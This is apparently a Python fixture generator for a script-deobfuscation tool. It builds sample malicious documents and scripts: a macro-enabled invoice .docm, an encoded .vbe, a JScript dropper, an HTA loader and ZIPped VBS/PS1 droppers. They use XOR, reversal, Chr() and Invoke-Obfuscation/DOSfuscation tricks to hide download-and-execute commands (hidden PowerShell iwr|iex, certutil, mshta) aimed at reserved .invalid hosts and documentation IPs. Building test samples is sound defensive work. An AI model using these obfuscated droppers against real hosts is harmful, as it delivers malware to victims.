#!/usr/bin/env python3
# scripts/misc/generate_script_obfuscation_examples.py — fixture generator for
# the VBScript / VBA / JScript / PowerShell / cmd.exe deobfuscation examples:
#
#   examples/office/obfuscated-macro.docm         a macro whose strings come
#       from a hex decoder function in a second module, StrReverse and Chr()
#       arithmetic (the macro_pack shape)
#   examples/windows-scripts/execute-onion.vbe    a Script Encoder file whose
#       VBScript runs an XOR-decoded layer that Executes a reversed layer
#   examples/windows-scripts/wsh-dropper.js       JScript for Windows Script
#       Host: character codes with a key, a reversed string, a COM name built
#       from pieces, an eval layer
#   examples/web/obfuscated-loader.hta            an HTA whose VBScript block
#       builds its command from Chr() codes and a Replace() of junk
#   examples/archives/vbs-dropper.zip             a ZIP holding a .vbs that
#       Executes a Chr()-encoded layer
#   examples/windows-scripts/ps-invoke-obfuscation.ps1   PowerShell in
#       Invoke-Obfuscation's shapes: XOR-ed character codes, then -f, ticks
#       and $ShellId around a download cradle
#   examples/windows-scripts/cmd-dosfuscation.bat  a batch file in
#       Invoke-DOSfuscation's reversed shape that starts PowerShell
#   examples/archives/ps-dropper.zip              a ZIP holding the .ps1 above
#
# All of them are inert: the hosts are on the reserved .invalid domain or in
# documentation ranges, and the VBA p-code is a stand-in, so nothing here
# would run as written.
#
# Run from the repo root:
#     python scripts/misc/generate_script_obfuscation_examples.py
import base64, io, json, pathlib, struct, sys, zipfile

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import vba_project_writer  # noqa: E402

ROOT = pathlib.Path(__file__).resolve().parent.parent.parent
EX = ROOT / 'examples'
FIXED_DATE = (2024, 1, 1, 0, 0, 0)


# ── Microsoft Script Encoder (the .vbe / .jse format) ───────────────────────
# Each encoded character code (9, 32..127 bar < > @) stands for one of three
# plain characters; which one applies is PICK[position % 64].
PICK = [0, 1, 2, 0, 1, 2, 1, 2, 2, 1, 2, 1, 0, 2, 1, 2, 0, 2, 1, 2, 0, 0, 1, 2, 2, 1, 0, 2, 1, 2, 2, 1,
        0, 0, 2, 1, 2, 1, 2, 0, 2, 0, 0, 1, 2, 0, 2, 1, 0, 2, 1, 2, 0, 0, 1, 2, 2, 0, 0, 1, 2, 0, 2, 1]
TABLE = dict((int(k), bytes.fromhex(v)) for k, v in (r.split(':') for r in (
    '9:576E7B 32:2E2D32 33:477530 34:7A5221 35:566029 36:42715B 37:6A5E38 38:2F4933 39:265C3D 40:496258 '
    '41:417D3A 42:342935 43:323665 44:5B2039 45:767C5C 46:727A56 47:437F73 48:386B66 49:39634E 50:703345 '
    '51:452B6B 52:686862 53:715159 54:4F6678 55:09765E 56:62317D 57:44644A 58:23546D 59:754371 61:7E3A60 '
    '63:5E7E53 65:774542 66:4A2C27 67:612A48 68:5D7472 69:222775 70:4B3731 71:6F4437 72:4E794D 73:3B5952 '
    '74:4C2F22 75:506F54 76:67266A 77:2A7247 78:7D6A64 79:74392D 80:547B20 81:2B3F7F 82:2D382E 83:2C774C '
    '84:30675D 85:6E537E 86:6B476C 87:66346F 88:357879 89:255D74 90:213043 91:642326 92:4D5A76 93:525B25 '
    '94:636C24 95:3F482B 96:7B5528 97:787023 98:296941 99:282E34 100:734C09 101:59212A 102:332444 103:7F4E3F '
    '104:6D5077 105:55093B 106:535655 107:7C7369 108:3A3561 109:5F6163 110:654B50 111:465867 112:583B51 '
    '113:315749 114:69224F 115:6C6D46 116:5A4D68 117:48257C 118:272836 119:5C4670 120:3D4A6E 121:24327A '
    '122:79412F 123:373D5F 124:605F4B 125:514F5A 126:20422C 127:366557').split(' ')))


def script_encode(plain: str) -> str:
    inv = [{}, {}, {}]
    for enc, row in sorted(TABLE.items()):
        for t in range(3):
            inv[t].setdefault(row[t], enc)
    out, idx, total = [], -1, 0
    for ch in plain:
        c = ord(ch)
        total += c
        if c < 128:
            idx += 1
        e = inv[PICK[idx % 64]].get(c)
        o = chr(e) if e is not None else ch
        o = {'\n': '@&', '\r': '@#', '>': '@*', '<': '@!', '@': '@$'}.get(o, o)
        out.append(o)
    le32 = lambda n: base64.b64encode(struct.pack('<I', n & 0xFFFFFFFF)).decode()[:6] + '=='
    return '#@~^' + le32(len(plain)) + ''.join(out) + le32(total) + '^#~@'


def vb_chr(s: str) -> str:
    return ' & '.join('Chr(%d)' % ord(c) for c in s)


def vb_quote(s: str) -> str:
    return '"' + s.replace('"', '""') + '"'


def vb_lit(s: str) -> str:
    parts = []
    for i, line in enumerate(s.split('\n')):
        if i:
            parts.append('vbLf')
        if line:
            parts.append(vb_quote(line))
    return ' & '.join(parts) or '""'


def zip_bytes(entries) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
        for name, data in entries:
            info = zipfile.ZipInfo(name, FIXED_DATE)
            info.compress_type = zipfile.ZIP_DEFLATED
            z.writestr(info, data)
    return buf.getvalue()


# ── The macro document ──────────────────────────────────────────────────────

def obfuscated_macro_docm() -> bytes:
    def hx(s):
        return s.encode('latin-1').hex().upper()
    helpers = (
        'Attribute VB_Name = "Helpers"\r\n'
        'Public Function Dk(ByVal s As String) As String\r\n'
        '    Dim i As Long\r\n'
        '    For i = 1 To Len(s) Step 2\r\n'
        '        Dk = Dk & Chr$(Val("&H" & Mid$(s, i, 2)) Xor 23)\r\n'
        '    Next i\r\n'
        'End Function\r\n')
    key = 23
    enc = lambda s: ''.join('%02X' % (ord(c) ^ key) for c in s)
    doc = (
        'Attribute VB_Name = "ThisDocument"\r\n'
        'Sub Document_Open()\r\n'
        '    Dim sh, c\r\n'
        '    Set sh = CreateObject(StrReverse("llehS.tpircSW"))\r\n'
        '    c = Dk("' + enc('powershell -nop -w hidden -c ') + '")\r\n'
        '    c = c & ' + ' & '.join('Chr(%d + %d)' % (ord(ch) - 7, 7) for ch in 'iwr ') + '\r\n'
        '    c = c & Dk("' + enc('https://macro.example.invalid/update.ps1') + '") & " | iex"\r\n'
        '    sh.Run c, 0, False\r\n'
        'End Sub\r\n')
    project = vba_project_writer.build([
        {'name': 'ThisDocument', 'source': doc, 'pcode': vba_project_writer.pcode_with_strings('llehS.tpircSW'), 'document': True},
        {'name': 'Helpers', 'source': helpers, 'pcode': vba_project_writer.pcode_with_strings()},
    ])
    content_types = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
</Types>
'''
    root_rels = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>
'''
    doc_rels = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
</Relationships>
'''
    document = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Invoice 2024-0117. Enable content to view the document.</w:t></w:r></w:p>
  </w:body>
</w:document>
'''
    return zip_bytes([
        ('[Content_Types].xml', content_types),
        ('_rels/.rels', root_rels),
        ('word/document.xml', document),
        ('word/_rels/document.xml.rels', doc_rels),
        ('word/vbaProject.bin', project),
    ])


# ── Scripts ─────────────────────────────────────────────────────────────────

ONION_PAYLOAD = (
    'Set x = CreateObject("MSXML2.XMLHTTP")\n'
    'x.Open "GET", "http://198.51.100.23/stage3.bin", False\n'
    'x.Send\n'
    'Set s = CreateObject("ADODB.Stream")\n'
    's.Type = 1\n'
    's.Open\n'
    's.Write x.ResponseBody\n'
    's.SaveToFile CreateObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%") & "\\stage3.exe", 2')


def execute_onion_vbe() -> str:
    inner = 'Execute StrReverse(' + vb_lit(ONION_PAYLOAD[::-1]) + ')'
    key = 41
    hexed = ''.join('%02X' % (ord(c) ^ key) for c in inner)
    outer = (
        "' Loupe example: inert, the hosts are documentation addresses.\n"
        'Function Q(h)\n'
        '    Dim i, r\n'
        '    For i = 1 To Len(h) Step 2\n'
        '        r = r & Chr(CInt("&H" & Mid(h, i, 2)) Xor ' + str(key) + ')\n'
        '    Next\n'
        '    Q = r\n'
        'End Function\n'
        'Execute Q("' + hexed + '")\n')
    return script_encode(outer)


def wsh_dropper_js() -> str:
    k = 11
    cmd = 'powershell -nop -w hidden -c "iwr https://jscript.example.invalid/p.ps1 -OutFile $env:TEMP\\p.ps1; & $env:TEMP\\p.ps1"'
    codes = ', '.join(str(ord(c) + k) for c in cmd)
    layer = 'var w = new ActiveXObject(["WScr", "ipt.", "Shell"].join(""));\nw.Run(d([' + codes + ']), 0);'
    return (
        '// Loupe example: inert, the host is on the reserved .invalid domain.\n'
        'function d(a) { var s = ""; for (var i = 0; i < a.length; i++) { s += String.fromCharCode(a[i] - ' + str(k) + '); } return s; }\n'
        'var l = ' + json.dumps(layer[::-1]) + ';\n'
        'eval(l.split("").reverse().join(""));\n')


def obfuscated_loader_hta() -> str:
    junk = '%~'
    cmd = 'mshta http://203.0.113.41/next.hta'
    noisy = ''.join(c + (junk if i % 3 == 1 else '') for i, c in enumerate(cmd))
    return (
        '<html>\n<head>\n<title>Update</title>\n'
        '<HTA:APPLICATION ID="upd" APPLICATIONNAME="Update" WINDOWSTATE="minimize" SHOWINTASKBAR="no"/>\n'
        '<script language="VBScript">\n'
        "' Loupe example: inert, the host is a documentation address.\n"
        'Sub Window_OnLoad\n'
        '    Dim o, c\n'
        '    Set o = CreateObject(' + vb_chr('WScript.Shell') + ')\n'
        '    c = Replace(' + vb_quote(noisy) + ', ' + vb_quote(junk) + ', "")\n'
        '    o.Run c, 0, False\n'
        '    window.close\n'
        'End Sub\n'
        '</script>\n</head>\n<body></body>\n</html>\n')


def vbs_dropper_zip() -> bytes:
    payload = 'CreateObject("WScript.Shell").Run "cmd /c certutil -urlcache -split -f http://zip.example.invalid/a.exe %TEMP%\\a.exe && %TEMP%\\a.exe", 0, False'
    vbs = ("' Loupe example: inert, the host is on the reserved .invalid domain.\n"
           'ExecuteGlobal ' + vb_chr(payload) + '\n')
    return zip_bytes([('Invoice_2024-0117.vbs', vbs.encode('latin-1'))])


# ── PowerShell and cmd.exe ──────────────────────────────────────────────────
# The shapes Invoke-Obfuscation and Invoke-DOSfuscation write, by hand: the
# outer layer is character codes XOR-ed with a key and split on junk; the
# script it runs builds its command names with -f, ticks and the letters of
# $ShellId; the batch file reads a reversed command a character at a time
# with delayed expansion and starts PowerShell with a -f reordered script.

def ps_quote(s: str) -> str:
    return "'" + s.replace("'", "''") + "'"


def ps_format(s: str, n: int = 4) -> str:
    # ('{2}{0}{1}' -f 'b','c','a') — the pieces of s, out of order.
    step = max(1, -(-len(s) // n))
    pieces = [s[i:i + step] for i in range(0, len(s), step)]
    order = list(range(len(pieces)))[::-1]
    fmt = ''.join('{%d}' % order.index(i) for i in range(len(pieces)))
    return "('" + fmt + "' -f " + ','.join(ps_quote(pieces[i]) for i in order) + ')'


def ps_invoke_obfuscation() -> str:
    inner = (".(" + ps_format('New-Object') + ") Net.WebClient | Set-Variable w\n"
             "$u = " + ps_format('https://update.example.invalid/stage2.ps1') + "\n"
             ".($ShellId[1]+$ShellId[13]+'x') ($w." + "('Down'+'loadString').Invoke($u))\n")
    key = 0x4B
    seps = 'qZ%'
    codes = [str(ord(c) ^ key) for c in inner]
    body = ''.join(c + seps[i % len(seps)] for i, c in enumerate(codes))[:-1]
    return ("# Loupe example: inert, the host is on the reserved .invalid domain.\n"
            "# Invoke-Obfuscation's shapes: XOR-ed character codes split on junk, run by\n"
            "# the letters of $PSHome; inside, command names built with -f and $ShellId.\n"
            "&( $PSHome[4]+$PSHome[30]+'x') ( -JoIn('" + body + "'.sPlIt('" + seps + "') | % { [cHaR]( $_ -bXOr 0x" + format(key, 'X') + " ) }))\n")


def cmd_dosfuscation_bat() -> str:
    ps = "iex (" + ps_format("(New-Object Net.WebClient).DownloadString('https://cdn.example.invalid/p.ps1')") + ")"
    cmd = 'powershell -nop -w hidden -c ' + ps
    rev = cmd[::-1]
    n = len(rev)
    return ('@echo off\r\n'
            'rem Loupe example: inert, the host is on the reserved .invalid domain.\r\n'
            'rem Invoke-DOSfuscation\'s reversed shape: the command, backwards, read a character\r\n'
            'rem at a time with delayed expansion; the PowerShell it starts reorders its pieces.\r\n'
            '^c^m%COMSPEC:~-5,1% /V:ON /C "set R=' + rev + '&& f^or /L %%i in (' + str(n - 1) + ',-1,0) do set Q=!Q!!R:~%%i,1!&& if %%i==0 c^all %%Q:~3%%"\r\n')


def ps_dropper_zip() -> bytes:
    return zip_bytes([('Invoice_2024-0117.ps1', ps_invoke_obfuscation().encode('latin-1'))])


def main():
    out = {
        EX / 'windows-scripts' / 'ps-invoke-obfuscation.ps1': ps_invoke_obfuscation().encode('latin-1'),
        EX / 'windows-scripts' / 'cmd-dosfuscation.bat': cmd_dosfuscation_bat().encode('latin-1'),
        EX / 'archives' / 'ps-dropper.zip': ps_dropper_zip(),
        EX / 'office' / 'obfuscated-macro.docm': obfuscated_macro_docm(),
        EX / 'windows-scripts' / 'execute-onion.vbe': execute_onion_vbe().encode('latin-1'),
        EX / 'windows-scripts' / 'wsh-dropper.js': wsh_dropper_js().encode('latin-1'),
        EX / 'web' / 'obfuscated-loader.hta': obfuscated_loader_hta().encode('latin-1'),
        EX / 'archives' / 'vbs-dropper.zip': vbs_dropper_zip(),
    }
    for path, data in out.items():
        path.write_bytes(data)
        print('wrote', path.relative_to(ROOT), len(data), 'bytes')


if __name__ == '__main__':
    main()
